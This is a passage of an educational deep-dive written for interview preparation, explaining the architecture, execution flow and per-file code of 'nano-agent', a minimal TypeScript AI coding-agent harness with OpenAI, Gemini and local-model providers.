# Nano-Agent: Complete Deep Dive for Interview Preparation

---

# Part 1 — High-Level Overview

## 1.1 What Problem Does This Project Solve?

Large Language Models (LLMs) like GPT-4 or Gemini are powerful at generating text, but they are **stateless HTTP endpoints**. You send them a prompt, they return a completion. That's it. They cannot:

- Read files on your computer
- Run shell commands
- Remember what they said 30 seconds ago
- Decide to perform a multi-step task autonomously
- Know anything about your specific project

**An AI harness solves this problem.** It wraps an LLM inside a loop that gives it:

1. **Memory** — conversation history so the model knows what happened before
2. **Tools** — functions the model can call to interact with the real world (read files, run commands, etc.)
3. **Autonomy** — a loop that keeps running until the model says "I'm done", allowing multi-step reasoning
4. **Context** — project-specific information injected into the system prompt so the model understands your codebase

Without a harness, an LLM is just a text-in/text-out API. With a harness, it becomes an **agent** — a system that can reason, act, observe results, and iterate.

## 1.2 What Is an AI Harness?

> **Concept: AI Harness**
> An AI harness (also called an "agent framework" or "agent runtime") is the infrastructure code that sits between a human user and an LLM. It manages the conversation lifecycle, converts the LLM's intent to call functions into actual function executions, feeds results back, and repeats until the task is complete.

Think of it like this: the LLM is the brain, the harness is the body. The brain decides what to do; the body (harness) actually does it and reports back what happened.

Products like Claude Code, Gemini CLI, GitHub Copilot Agent, and Cursor all have a harness at their core. This project is a simplified, educational version of that same pattern.

## 1.3 Major Components

```
┌─────────────────────────────────────────────────────────────────────┐
│                        nano-agent Architecture                       │
├─────────────────────────────────────────────────────────────────────┤
│                                                                      │
│  ┌──────────┐    ┌─────────┐    ┌───────────┐    ┌───────────────┐  │
│  │   CLI    │───▸│  Agent  │───▸│ AgentLoop │───▸│  LLMProvider  │  │
│  │ index.ts │    │ Agent.ts│    │AgentLoop.ts│   │ (OpenAI/      │  │
│  └──────────┘    └────┬────┘    └─────┬─────┘   │  Gemini/etc.) │  │
│                       │               │          └───────────────┘  │
│                       │               │                              │
│                  ┌────┴────┐    ┌─────┴──────┐                      │
│                  │ Project │    │    Tool     │                      │
│                  │ Context │    │  Registry   │                      │
│                  └────┬────┘    └─────┬──────┘                      │
│                       │               │                              │
│                  ┌────┴────┐    ┌─────┴──────┐                      │
│                  │ System  │    │  Builtin   │                      │
│                  │ Prompt  │    │   Tools    │                      │
│                  │coding.md│    │ (8 tools)  │                      │
│                  └─────────┘    └────────────┘                      │
│                                                                      │
│  ┌──────────────┐  ┌─────────┐  ┌──────────┐                       │
│  │ Conversation │  │  Logger │  │  Retry   │                       │
│  │  (Memory)    │  │         │  │  Utility │                       │
│  └──────────────┘  └─────────┘  └──────────┘                       │
└─────────────────────────────────────────────────────────────────────┘
```

Here's what each component does:

| Component | File(s) | Responsibility |
|---|---|---|
| **CLI** | `src/cli/index.ts` | Entry point. Parses command-line args, creates provider, creates Agent, starts REPL or one-shot mode |
| **Agent** | `src/agent/Agent.ts` | Orchestrator. Owns the conversation, registry, and system prompt. Coordinates everything |
| **AgentLoop** | `src/agent/AgentLoop.ts` | Pure execution loop. Calls LLM → checks for tool calls → executes tools → repeats |
| **LLMProvider** | `src/providers/*.ts` | Abstraction over different LLM APIs (OpenAI, Gemini, local models) |
| **ToolRegistry** | `src/tools/ToolRegistry.ts` | Stores tools, validates arguments, routes execution |
| **Tool** | `src/tools/Tool.ts` | Defines what a tool looks like + Zod-to-JSON-Schema conversion |
| **BuiltinTools** | `src/tools/BuiltinTools.ts` | 8 file system and shell tools the agent can use |
| **Conversation** | `src/memory/Conversation.ts` | In-memory ordered list of messages (the agent's "memory") |
| **ProjectContext** | `src/project/ProjectContext.ts` | Auto-detects project root, generates directory tree, loads config files |
| **System Prompt** | `src/prompts/coding.md` | Template with placeholders for dynamic project context |
| **Logger** | `src/utils/logger.ts` | Colored terminal output with chalk |
| **Retry** | `src/utils/retry.ts` | Exponential backoff with jitter for transient API failures |

## 1.4 How Components Interact

The interaction follows a clear pipeline:

```
User Input
    │
    ▼
CLI (parse args, create provider)
    │
    ▼
Agent (load system prompt, build conversation)
    │
    ▼
AgentLoop ◄────────────────────────────────┐
    │                                       │
    ├──▸ Provider.stream() ──▸ LLM API     │
    │         │                             │
    │         ▼                             │
    │    Stream chunks back                 │
    │    (text + tool call deltas)          │
    │         │                             │
    │         ▼                             │
    │    Accumulate into complete response   │
    │         │                             │
    │         ▼                             │
    │    Add assistant message to memory     │
    │         │                             │
    │    ┌────┴────┐                        │
    │    │ Tools?  │                        │
    │    └────┬────┘                        │
    │    No   │   Yes                       │
    │    │    │    │                         │
    │    ▼    │    ▼                         │
    │  DONE   │  Execute tools concurrently │
    │         │    │                         │
    │         │    ▼                         │
    │         │  Add tool results to memory  │
    │         │    │                         │
    │         └────┴────────────────────────┘
```

The key insight: **the loop terminates when the LLM returns a response with zero tool calls.** That's the signal that the model believes the task is complete.

---

# Part 2 — Complete Execution Flow

Let me trace every single step that happens when you run:
```bash
node dist/cli/index.js "Find all TypeScript files in the src directory"
```

## Step 1: Node.js loads [index.ts](file:///home/maestro/dev/agent-harness/nano-agent/src/cli/index.ts)

The `package.json` field `"main": "dist/cli/index.js"` points here. The file has a shebang (`#!/usr/bin/env node`) making it executable directly.

The file begins by importing all dependencies and creating a `Commander` program:

```typescript
const program = new Command();
const logger = new Logger(false);  // verbose=false by default
```

> **Concept: Commander**
> Commander is a CLI framework that parses command-line arguments into structured options. Instead of manually parsing `process.argv`, Commander handles flags like `--provider`, `--model`, `--verbose` and extracts positional arguments like the task string.

## Step 2: Commander parses arguments

The program is configured with these options (lines 15-29):
- `-p, --provider <provider>` → defaults to `"openai"`
- `-m, --model <model>` → optional model override
- `-s, --system <path>` → optional custom system prompt path
- `-u, --base-url <url>` → defaults to `"http://localhost:8080/v1"` for local models
- `-v, --verbose` → defaults to `false`
- `--no-stream` → disables streaming
- `[task]` → positional argument, the one-shot task

For our example command, Commander will produce:
```
options = { provider: "openai", verbose: false, stream: true }
task = "Find all TypeScript files in the src directory"
```

## Step 3: API key validation and Provider creation (lines 33-65)

The CLI does a `switch`-style check on `providerName`:

```typescript
if (providerName === "openai") {
  if (!process.env.OPENAI_API_KEY) {
    logger.error("Missing OPENAI_API_KEY...");
    process.exit(1);
  }
  provider = new OpenAIProvider(process.env.OPENAI_API_KEY);
}
```

> **Concept: Provider Abstraction**
> A "provider" is an implementation of an interface that knows how to talk to a specific LLM API. The rest of the codebase never knows or cares whether it's talking to OpenAI, Gemini, or a local model. It just calls `provider.stream()` and gets back chunks. This is the **Strategy Pattern** — you swap the strategy (provider) without changing the algorithm (agent loop).

The provider is instantiated with the API key and internally creates the SDK client. For OpenAI:
```typescript
this.client = new OpenAI({ apiKey: key || "dummy-key" });
```

## Step 4: Agent creation (lines 68-73)

```typescript
const agent = new Agent({
  provider,                          // the LLM provider we just created
  systemPromptPath: options.system,  // undefined (using default)
  verbose: options.verbose,          // false
  model: options.model,              // undefined (using provider default)
});
```

Inside the `Agent` constructor ([Agent.ts](file:///home/maestro/dev/agent-harness/nano-agent/src/agent/Agent.ts) lines 34-52):

1. **Stores the provider** — `this.provider = options.provider`
2. **Creates a ToolRegistry** — `this.registry = new ToolRegistry()` (empty `Map<string, Tool>`)
3. **Creates a Conversation** — `this.conversation = new Conversation()` (empty `Message[]`)
4. **Registers all default tools** — loops through `defaultTools` (8 tools) and calls `this.registry.register(t)` for each
5. **Sets the system prompt path** — defaults to `path.resolve(__dirname, "../prompts/coding.md")`

At this point, the Agent exists with:
- A provider (OpenAI)
- A registry with 8 tools registered
- An empty conversation
- A path to the system prompt template

## Step 5: Event handler creation (lines 78-106)

The CLI creates an event handler using the closure pattern:

```typescript
const createEventHandler = () => {
  let accumulatedText = "";
  return (event: LoopEvent) => {
    switch (event.type) {
      case "iteration_start": logger.iterationStart(event.iteration!); break;
      case "text":
        if (isStreamingDisabled) accumulatedText += event.text!;
        else logger.stream(event.text!);
        break;
      case "tool_call_start": logger.toolCall(...); break;
      case "tool_call_end": logger.toolResult(...); break;
      case "iteration_end":
        if (isStreamingDisabled && accumulatedText) {
          logger.stream(accumulatedText + "\n");
          accumulatedText = "";
        }
        break;
    }
  };
};
```

> **Concept: Event-Driven Architecture**
> Instead of the agent loop directly calling `console.log`, it emits structured events. The caller (CLI) decides what to do with them. This is a **separation of concerns** — the loop is a pure engine that doesn't know about terminals, colors, or UI. The event handler is the adapter between the engine and the presentation layer.

> **Concept: Streaming**
> When an LLM generates text, it produces tokens one at a time. Instead of waiting for the entire response (which could take 10+ seconds), streaming sends each token as it's generated. The user sees text appearing character by character, which feels responsive. Without streaming, the user stares at a blank screen for seconds. With streaming, they see immediate feedback.

## Step 6: One-shot execution begins (lines 108-117)

Since `task` is `"Find all TypeScript files..."` and is not `"chat"`, we enter one-shot mode:

```typescript
await agent.run(task, createEventHandler());
```

## Step 7: Inside `agent.run()` — Project Discovery ([Agent.ts](file:///home/maestro/dev/agent-harness/nano-agent/src/agent/Agent.ts) lines 95-126)

### Step 7a: `discoverProject(process.cwd())`

This calls [ProjectContext.ts](file:///home/maestro/dev/agent-harness/nano-agent/src/project/ProjectContext.ts). Here's what happens:

**Finding the project root** (`findProjectRoot`, lines 16-48):

```
Starting at /home/maestro/dev/agent-harness/nano-agent
  Check for .git        → FOUND! Return this directory
```

The function walks up the directory tree checking for "marker" files (`.git`, `package.json`, `tsconfig.json`, `Cargo.toml`, `go.mod`, `pyproject.toml`, `requirements.txt`, `README.md`). The first directory containing any marker is considered the project root.

> **Why multiple markers?** Because this agent is language-agnostic. A Rust project has `Cargo.toml`, a Go project has `go.mod`, a Python project has `pyproject.toml`. By checking all of these, the agent works with any project type.

**Generating the directory tree** (`generateTree`, lines 51-93):

This produces a 2-level-deep ASCII tree of the project, ignoring `node_modules`, `.git`, `dist`, `build`, `.next`, `.pi`. The output looks like:

```
- CHUM/
  - package.json
  - pages/
  - styles/
- README.md
- chumma.py
- package.json
- src/
  - agent/
  - cli/
  - memory/
  ...
- tests/
  - agent-loop.test.ts
  ...
- tsconfig.json
```

**Loading context files** (lines 100-127):

The function tries to read `README.md`, `package.json`, `tsconfig.json`, `Cargo.toml`, `go.mod`, and `pyproject.toml` from the project root. Each file is capped at 10,000 characters, and files larger than 50KB are skipped entirely.

> **Why cap the size?** Because this content goes into the system prompt, which goes into the LLM's context window. LLMs have a finite context window (e.g., 128K tokens for GPT-4o). Stuffing in a 500KB README would waste precious context space.

> **Concept: Context Window**
> An LLM can only "see" a fixed amount of text at a time. This is called the context window, measured in tokens. A token is roughly ¾ of a word. GPT-4o has 128K tokens (~96,000 words). Everything — system prompt, conversation history, tool definitions, tool results — must fit within this window. If it overflows, older messages get truncated or the API returns an error.

The result is a `ProjectContext` object:
```typescript
{
  root: "/home/maestro/dev/agent-harness/nano-agent",
  directoryTree: "- CHUM/\n  - package.json\n  ...",
  contextFiles: [
    { path: "README.md", content: "# Minimal TS Coding Agent..." },
    { path: "package.json", content: '{"name":"nano-agent",...}' },
    { path: "tsconfig.json", content: '{"compilerOptions":...}' }
  ]
}
```

### Step 7b: `loadSystemPrompt(projectContext)`

The Agent reads [coding.md](file:///home/maestro/dev/agent-harness/nano-agent/src/prompts/coding.md) from disk and performs template substitution:

```
{{DATE}}                  → "2026-07-31"
{{CWD}}                   → "/home/maestro/dev/agent-harness/nano-agent"
{{PROJECT_ROOT}}          → "/home/maestro/dev/agent-harness/nano-agent"
{{PROJECT_FILES}}         → the directory tree string
{{PROJECT_CONTEXT_FILES}} → formatted README + package.json + tsconfig.json
```

> **Concept: System Prompt**
> A system prompt is a special message (role: "system") placed at the beginning of the conversation. It defines the LLM's persona, capabilities, and constraints. The model treats it as foundational instructions. It's like giving a new employee their job description before they start working.

> **Concept: Prompt Engineering**
> Prompt engineering is the practice of carefully crafting the text you send to an LLM to get the best possible output. The system prompt in this project is an example: it tells the model to be autonomous, concise, verify changes, and handle errors. Each guideline shapes the model's behavior.

The fully rendered system prompt ends up being roughly 2,000-4,000 tokens containing:
- The model's role ("You are a helpful and autonomous TypeScript coding agent")
- The current date and working directory
- A directory tree of the project
- Contents of key config files (README, package.json, tsconfig)
- Behavioral guidelines

### Step 7c: Initialize conversation (lines 106-108)

```typescript
this.conversation.clear();  // Reset (important for one-shot mode)
this.conversation.add({ role: "system", content: systemPrompt });
this.conversation.add({ role: "user", content: task });
```

The conversation now has exactly 2 messages:
```
[0] { role: "system", content: "<the entire system prompt>" }
[1] { role: "user",   content: "Find all TypeScript files in the src directory" }
```

### Step 7d: Enter the agent loop (lines 111-125)

```typescript
await runAgentLoop(
  this.provider,       // OpenAIProvider
  this.conversation,   // [system, user] messages
  this.registry,       // 8 registered tools
  { maxIterations: undefined, temperature: undefined, model: undefined },
  (event) => { if (eventHandler) eventHandler(event); }
);
```

## Step 8: Inside `runAgentLoop()` — The Heart of the System

This is [AgentLoop.ts](file:///home/maestro/dev/agent-harness/nano-agent/src/agent/AgentLoop.ts), the most important 140 lines in the entire project.

> **Concept: Agent / Agentic Loop**
> An "agent" in AI is a system that can perceive its environment, reason about what to do, take actions, and observe the results — in a loop. The "agentic loop" is this cycle: **Think → Act → Observe → Repeat**. It's the core pattern that separates a simple chatbot from an autonomous coding agent.

### Iteration 1: The LLM decides to use a tool

**Step 8a: Get messages and tool definitions (lines 34-35)**

```typescript
const messages = conversation.getAll();  // [system, user]
const tools = registry.getDefinitions(); // 8 tool definitions as JSON Schema
```

`registry.getDefinitions()` calls `getToolDefinition()` for each registered tool, which calls `zodToJsonSchema()` to convert the Zod schema into JSON Schema format.

> **Concept: Tool Calling / Function Calling**
> Modern LLMs have a special capability: instead of (or in addition to) generating text, they can output a structured "I want to call function X with arguments Y" signal. The LLM doesn't execute anything — it just expresses intent. The harness then actually executes the function and feeds the result back. This is called "tool calling" (OpenAI) or "function calling" (Gemini). It's how the LLM interacts with the real world.

> **How does the LLM know what tools exist?** We send the tool definitions alongside the messages in every API call. The definitions include the tool's name, description, and a JSON Schema of its parameters. The LLM reads these definitions and decides which tools to call based on the user's request.

For example, the `list_directory` tool becomes:
```json
{
  "name": "list_directory",
  "description": "List the files and folders directly inside a directory.",
  "parameters": {
    "type": "object",
    "properties": {
      "path": {
        "type": "string",
        "description": "Relative or absolute path to list. Defaults to current working directory."
      }
    }
  }
}
```

**Step 8b: Call the provider's stream (lines 38-41)**

```typescript
const chunkStream = provider.stream(messages, tools, {
  temperature: options.temperature,
  model: options.model,
});
```

This enters [OpenAIProvider.ts](file:///home/maestro/dev/agent-harness/nano-agent/src/providers/OpenAIProvider.ts) `stream()` method (lines 109-147).

Inside:
1. Messages are mapped to OpenAI's format via `mapMessages()` (system → system, user → user, assistant → assistant with tool_calls, tool → tool with tool_call_id)
2. Tools are mapped to OpenAI's format via `mapTools()` (wrapped in `{ type: "function", function: { name, description, parameters } }`)
3. The API call is wrapped in `withRetry()` for resilience
4. `stream: true` is set on the API call

The OpenAI SDK returns an `AsyncIterable<ChatCompletionChunk>`. Each chunk contains a small piece of the response — maybe a few tokens of text, or a piece of a tool call.

**Step 8c: Accumulate chunks (lines 43-67)**

```typescript
let accumulatedText = "";
const toolCallsAccumulated: Array<{ id?: string; name?: string; arguments: string }> = [];

for await (const chunk of chunkStream) {
  if (chunk.text) {
    accumulatedText += chunk.text;
    emit({ type: "text", text: chunk.text });  // Stream to user in real-time
  }
  if (chunk.toolCallDeltas) {
    for (const delta of chunk.toolCallDeltas) {
      // Tool calls arrive in pieces — accumulate them by index
      if (!toolCallsAccumulated[delta.index]) {
        toolCallsAccumulated[delta.index] = { arguments: "" };
      }
      const acc = toolCallsAccumulated[delta.index];
      if (delta.id) acc.id = delta.id;
      if (delta.name) acc.name = delta.name;
      if (delta.arguments) acc.arguments += delta.arguments;
    }
  }
}
```

> **Why do tool calls arrive in deltas?** Because when streaming, the LLM doesn't output the entire tool call at once. The function name might come in one chunk, and the JSON arguments might be split across 5 chunks. Each chunk has an `index` to identify which tool call it belongs to (the LLM can call multiple tools in one turn). The harness must accumulate these pieces until the stream ends.

For our example, the LLM might decide to call `run_shell_command` with `find src -name "*.ts"`. The chunks would look like:

```
Chunk 1: { toolCallDeltas: [{ index: 0, id: "call_abc", name: "run_shell_command" }] }
Chunk 2: { toolCallDeltas: [{ index: 0, arguments: '{"command":' }] }
Chunk 3: { toolCallDeltas: [{ index: 0, arguments: ' "find src -name \\"*.ts\\""}' }] }
```

After accumulation:
```typescript
toolCallsAccumulated[0] = {
  id: "call_abc",
  name: "run_shell_command",
  arguments: '{"command": "find src -name \\"*.ts\\""}'
}
```

**Step 8d: Map accumulated calls to ToolCall interface (lines 70-82)**

```typescript
const toolCalls: ToolCall[] = [];
for (const acc of toolCallsAccumulated) {
  if (acc && acc.name) {
    toolCalls.push({
      id: acc.id || `call_${acc.name}_${Date.now()}`,
      type: "function",
      function: { name: acc.name, arguments: acc.arguments },
    });
  }
}
```

**Step 8e: Add assistant message to conversation history (lines 85-90)**

```typescript
const assistantMessage: Message = {
  role: "assistant",
  content: accumulatedText || null,  // null if no text, only tool calls
  ...(toolCalls.length > 0 ? { tool_calls: toolCalls } : {}),
};
conversation.add(assistantMessage);
```

The conversation now has:
```
[0] { role: "system",    content: "<system prompt>" }
[1] { role: "user",      content: "Find all TypeScript files..." }
[2] { role: "assistant", content: null, tool_calls: [{ id: "call_abc", function: { name: "run_shell_command", arguments: '{"command":"find src..."}' }}] }
```

**Step 8f: Check for termination (lines 94-97)**

```typescript
if (toolCalls.length === 0) {
  break;  // No tools called → task is complete
}
```

Tool calls exist, so we continue.

**Step 8g: Execute tools concurrently (lines 100-129)**

```typescript
const toolResults = await Promise.all(
  toolCalls.map(async (tc) => {
    emit({ type: "tool_call_start", toolCallName: tc.function.name, toolCallArgs: tc.function.arguments });
    
    let result: string;
    try {
      const parsedArgs = JSON.parse(tc.function.arguments || "{}");
      result = await registry.execute(tc.function.name, parsedArgs);
    } catch (err: any) {
      result = `Error executing tool "${tc.function.name}": ${err.message}`;
    }
    
    emit({ type: "tool_call_end", toolCallName: tc.function.name, toolResult: result });
    
    return {
      role: "tool" as const,
      tool_call_id: tc.id,
      name: tc.function.name,
      content: result,
    };
  })
);
```

> **Concept: Concurrent Tool Execution**
> `Promise.all` runs all tool executions in parallel. If the LLM asks to read 3 files in one turn, all 3 reads happen simultaneously, not one after another. This is a significant performance optimization.

Inside `registry.execute()` ([ToolRegistry.ts](file:///home/maestro/dev/agent-harness/nano-agent/src/tools/ToolRegistry.ts) lines 26-39):
1. Look up the tool by name from the Map
2. Validate arguments using Zod: `tool.schema.safeParseAsync(args)`
3. If validation fails, throw an error with details
4. If validation passes, call `tool.execute(parsed.data)`

For our `run_shell_command` tool, the `execute` function ([BuiltinTools.ts](file:///home/maestro/dev/agent-harness/nano-agent/src/tools/BuiltinTools.ts) lines 201-219) spawns a child process:
```typescript
exec(args.command, { cwd: process.cwd() }, (error, stdout, stderr) => {
  // Collects stdout, stderr, and exit code into a single string result
});
```

The result might be:
```
src/agent/Agent.ts
src/agent/AgentLoop.ts
src/cli/index.ts
src/memory/Conversation.ts
...
```

**Step 8h: Append tool results to conversation (lines 132-134)**

```typescript
for (const result of toolResults) {
  conversation.add(result);
}
```

The conversation now has:
```
[0] system:    <system prompt>
[1] user:      "Find all TypeScript files..."
[2] assistant: tool_calls: [run_shell_command({command: "find src -name '*.ts'"})]
[3] tool:      "src/agent/Agent.ts\nsrc/agent/AgentLoop.ts\n..."
```

### Iteration 2: The LLM responds with text

The loop goes back to the top. `iteration` is now 2.

The entire conversation (all 4 messages) is sent to the LLM again. The LLM sees:
- The system prompt
- The user's question
- Its own decision to run a command
- The command's output

Now the LLM has all the information it needs. It generates a text response like:
```
Here are the TypeScript files in the src directory:
- src/agent/Agent.ts
- src/agent/AgentLoop.ts
...
```

This time, `toolCalls.length === 0`, so the loop breaks. The conversation now has 5 messages. The function returns, and control goes back to the CLI, which prints "Task completed successfully."

## Step 9: Execution ends

Back in the CLI:
```typescript
logger.success("\nTask completed successfully.");
```

The process exits naturally.

---

# Part 3 — Code Walkthrough

## 3.1 `src/cli/index.ts` — The Entry Point

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/cli/index.ts)

**Why it exists:** Every CLI application needs an entry point that parses user input and bootstraps the system. This file is the glue between the human and the agent.

**Responsibility:** 
- Parse CLI arguments
- Validate API keys
- Create the correct LLM provider
- Create the Agent
- Run in either one-shot mode or REPL (chat) mode
- Handle events from the agent loop (streaming text, tool calls)

**Key design decisions:**

1. **Provider creation is in the CLI, not in the Agent.** This is intentional — the CLI is the configuration layer. The Agent doesn't know or care which provider it gets; it just uses the `LLMProvider` interface.

2. **Two modes: one-shot vs. chat.** One-shot calls `agent.run()` which clears conversation and does a single task. Chat calls `agent.chat()` which preserves conversation history across turns.

3. **The event handler closure.** The `createEventHandler` function returns a closure that captures `accumulatedText` in its scope. This is needed for `--no-stream` mode, where text is buffered until the iteration ends. Each call to `createEventHandler()` creates a fresh accumulator.

> **Concept: REPL (Read-Eval-Print Loop)**
> A REPL is an interactive programming environment that reads user input, evaluates it, prints the result, and loops. The `readline` module in Node.js provides this. In chat mode, the agent runs a REPL where each line of input becomes a new turn in the conversation.

**Callers:** None (this is the entry point)
**Calls:** `Agent`, `OpenAIProvider`, `GeminiProvider`, `OpenAICompatibleProvider`, `Logger`

---

## 3.2 `src/agent/Agent.ts` — The Orchestrator

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/agent/Agent.ts)

**Why it exists:** Something needs to own the lifecycle — creating the conversation, loading the system prompt, registering tools, and invoking the loop. The Agent is that owner.

**Responsibility:**
- Own the `Conversation`, `ToolRegistry`, and `LLMProvider`
- Load and template the system prompt
- Provide `run()` (one-shot) and `chat()` (multi-turn) methods
- Bridge between CLI and AgentLoop

**Key functions:**

### `constructor(options: AgentOptions)` (lines 34-52)
- Stores all options
- Creates a fresh `ToolRegistry` and `Conversation`
- Registers tools: either custom tools from `options.tools` or the 8 `defaultTools`
- Resolves the system prompt path

### `loadSystemPrompt(projectContext)` (lines 62-93)
- Reads the markdown template from disk
- Falls back to a hardcoded template if the file doesn't exist
- Formats context files as markdown code blocks
- Replaces `{{PLACEHOLDERS}}` with actual values

### `run(task, eventHandler)` (lines 95-126) — One-shot mode
1. Discover project context
2. Load system prompt
3. **Clear** conversation (fresh start)
4. Add system prompt + user task
5. Run agent loop

### `chat(task, eventHandler)` (lines 128-160) — Multi-turn mode
1. Discover project context
2. Load system prompt **only on first turn** (if conversation is empty)
3. **Don't clear** conversation (preserve history)
4. Add user message
5. Run agent loop

> **Design Decision: Why `run()` clears but `chat()` doesn't**
> In one-shot mode, each invocation is independent — there's no prior context to preserve. In chat mode, the whole point is to have a continuous conversation where the model remembers previous turns.

**Callers:** `cli/index.ts`
**Calls:** `AgentLoop.runAgentLoop()`, `ProjectContext.discoverProject()`, `ToolRegistry`, `Conversation`, `BuiltinTools`

---

## 3.3 `src/agent/AgentLoop.ts` — The Reasoning Engine

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/agent/AgentLoop.ts)

**Why it exists:** The core algorithm of an AI agent is the reason-act-observe loop. This file isolates that algorithm as a pure async function, separate from all configuration and lifecycle management.

**Responsibility:**
- Iterate up to `maxIterations` times
- Call the LLM provider's stream
- Accumulate text and tool call deltas
- Execute tool calls via the registry
- Manage conversation state
- Emit events for the UI layer

**Why it's a function, not a class:**

This is a deliberate design choice. `runAgentLoop` is a **pure function** — it takes all its dependencies as parameters and has no internal state. This makes it:
- Easy to test (pass in mock provider, mock registry)
- Easy to understand (no hidden state)
- Easy to compose (call from different contexts)

> **Concept: Dependency Injection (Manual)**
> Instead of the loop creating its own provider or registry, it receives them as parameters. This is dependency injection without a framework. The loop says "give me something that implements `LLMProvider`" and the caller decides what that is. In tests, it's a mock. In production, it's OpenAI.

**The LoopEvent interface** (lines 5-12):

```typescript
export interface LoopEvent {
  type: "text" | "tool_call_start" | "tool_call_end" | "iteration_start" | "iteration_end";
  text?: string;
  toolCallName?: string;
  toolCallArgs?: any;
  toolResult?: string;
  iteration?: number;
}
```

This is the contract between the engine and the UI. The engine emits these events; the UI (or tests) handle them.

**Critical implementation detail — the max iterations guard** (lines 137-139):

```typescript
if (iteration >= maxIterations) {
  throw new Error(`Agent stopped: reached maximum iterations (${maxIterations}).`);
}
```

This is a **safety valve**. Without it, if the LLM keeps calling tools forever (perhaps it's confused or stuck in a loop), the agent would run indefinitely, consuming API credits and potentially making destructive changes. The default is 10 iterations, which is generous for most tasks.

**Callers:** `Agent.run()`, `Agent.chat()`
**Calls:** `LLMProvider.stream()`, `ToolRegistry.execute()`, `Conversation.add()`

---

## 3.4 `src/providers/LLMProvider.ts` — The Provider Contract

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/providers/LLMProvider.ts)

**Why it exists:** This defines the shared interface that all LLM providers must implement. It's the **contract** that enables provider-agnosticism.

**Key types defined here:**

### `Message` (lines 10-14) — The universal message format

```typescript
export type Message =
  | { role: "system"; content: string }
  | { role: "user"; content: string }
  | { role: "assistant"; content: string | null; tool_calls?: ToolCall[] }
  | { role: "tool"; tool_call_id: string; name: string; content: string };
```

This is a **discriminated union** — the `role` field determines which shape the object has. This is the internal representation of a conversation turn. Each provider maps this to its own API format.

> **Why `content: string | null` for assistant?** Because when the assistant makes a tool call, it may have no text content — just the tool call. The `null` represents "I have nothing to say, but I want to call a function."

### `ToolCall` (lines 1-8) — What a tool invocation looks like

```typescript
export interface ToolCall {
  id: string;                    // Unique ID for correlating with results
  type: "function";              // Always "function" (future-proofing for other types)
  function: {
    name: string;                // Tool name, e.g. "read_file"
    arguments: string;           // JSON string of arguments
  };
}
```

> **Why is `arguments` a string, not an object?** Because it arrives from the LLM as a JSON string during streaming. Keeping it as a string defers parsing until execution time, which matches how OpenAI's API works. It's parsed only in the agent loop when actually executing the tool.

### `StreamChunk` (lines 33-42) — A single piece of a streaming response

```typescript
export interface StreamChunk {
  text?: string;                      // A piece of text content
  toolCallDeltas?: Array<{            // Partial tool call updates
    index: number;                    // Which tool call this delta belongs to
    id?: string;
    name?: string;
    arguments?: string;               // Partial JSON argument string
  }>;
  finishReason?: string | null;       // "stop", "tool_calls", etc.
}
```

### `LLMProvider` (lines 44-57) — The interface

```typescript
export interface LLMProvider {
  readonly name: string;
  generate(messages, tools, options?): Promise<LLMResponse>;
  stream(messages, tools, options?): AsyncIterable<StreamChunk>;
}
```

Two methods: `generate` for non-streaming (get the whole response at once) and `stream` for streaming (get it chunk by chunk). The agent loop only uses `stream`, but `generate` exists for potential future use or testing.

> **Concept: AsyncIterable**
> `AsyncIterable<StreamChunk>` means "a thing you can iterate over with `for await...of`". Each iteration yields one `StreamChunk`. The provider's `stream` method is an async generator — it uses `yield` to produce chunks one at a time as they arrive from the API.

**Callers:** Every provider implementation, AgentLoop, Agent
**Calls:** Nothing (it's just type definitions)

---

## 3.5 `src/providers/OpenAIProvider.ts` — OpenAI Implementation

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/providers/OpenAIProvider.ts)

**Why it exists:** Implements the `LLMProvider` interface for OpenAI's GPT models.

**Key methods:**

### `mapMessages()` (lines 22-56)
Converts the internal `Message[]` format to OpenAI's `ChatCompletionMessageParam[]`. The mapping is mostly 1:1, but it handles the discriminated union by checking each role.

### `mapTools()` (lines 58-68)
Wraps each `ToolDefinition` in OpenAI's `{ type: "function", function: {...} }` envelope.

### `stream()` (lines 109-147)
1. Maps messages and tools
2. Calls `this.client.chat.completions.create({ ..., stream: true })` wrapped in `withRetry()`
3. Iterates over the streaming response
4. Extracts `delta.content` (text) and `delta.tool_calls` (tool call pieces)
5. Yields `StreamChunk` objects

> **Design Decision: Default temperature = 0**
> `temperature: options?.temperature ?? 0` — the default is 0, meaning deterministic output. For a coding agent, you want consistency. Higher temperature (0.7-1.0) adds creativity but also randomness, which is bad when writing code.

**Callers:** `cli/index.ts` (creation), `AgentLoop` (usage via interface)
**Calls:** `openai` SDK, `withRetry()`

---

## 3.6 `src/providers/GeminiProvider.ts` — Google Gemini Implementation

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/providers/GeminiProvider.ts)

**Why it exists:** Implements the `LLMProvider` interface for Google's Gemini models.

**Key differences from OpenAI:**

1. **System instruction is separate.** Gemini doesn't put system messages in the `contents` array. Instead, it has a dedicated `systemInstruction` field. The `mapMessages()` method extracts system messages and concatenates them into a single string.

2. **Role mapping differs.** OpenAI uses `"assistant"`, Gemini uses `"model"`. OpenAI uses `"tool"` with `tool_call_id`, Gemini uses `"user"` with `functionResponse`. The mapping in lines 22-78 handles all of this.

3. **Tool format differs.** Gemini wraps all tool declarations inside a single `functionDeclarations` array within a tools array:
```typescript
[{ functionDeclarations: [{ name, description, parameters }, ...] }]
```

4. **Tool call IDs are synthetic.** Gemini doesn't return tool call IDs like OpenAI does, so the provider generates them: `gemini_call_${fc.name}_${i}_${Date.now()}`. This ensures uniqueness.

5. **Function call arguments are objects, not strings.** Gemini returns `args` as a parsed object; OpenAI returns `arguments` as a JSON string. The Gemini provider converts to string with `JSON.stringify(fc.args)` for consistency.

> **Design Decision: Provider abstraction pays off here.** The Gemini API is structurally different from OpenAI's, but the rest of the codebase doesn't know or care. The `GeminiProvider` handles all the translation internally.

**Callers:** `cli/index.ts` (creation), `AgentLoop` (usage via interface)
**Calls:** `@google/genai` SDK, `withRetry()`

---

## 3.7 `src/providers/OpenAICompatibleProvider.ts` — Local Model Support

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/providers/OpenAICompatibleProvider.ts)

**Why it exists:** Many local model servers (llama.cpp, Ollama, LM Studio, vLLM) expose an OpenAI-compatible API. This provider reuses the OpenAI SDK but points it at a custom base URL.

```typescript
this.client = new OpenAI({
  baseURL,     // e.g., "http://localhost:8080/v1"
  apiKey,      // often "no-key" for local
});
```

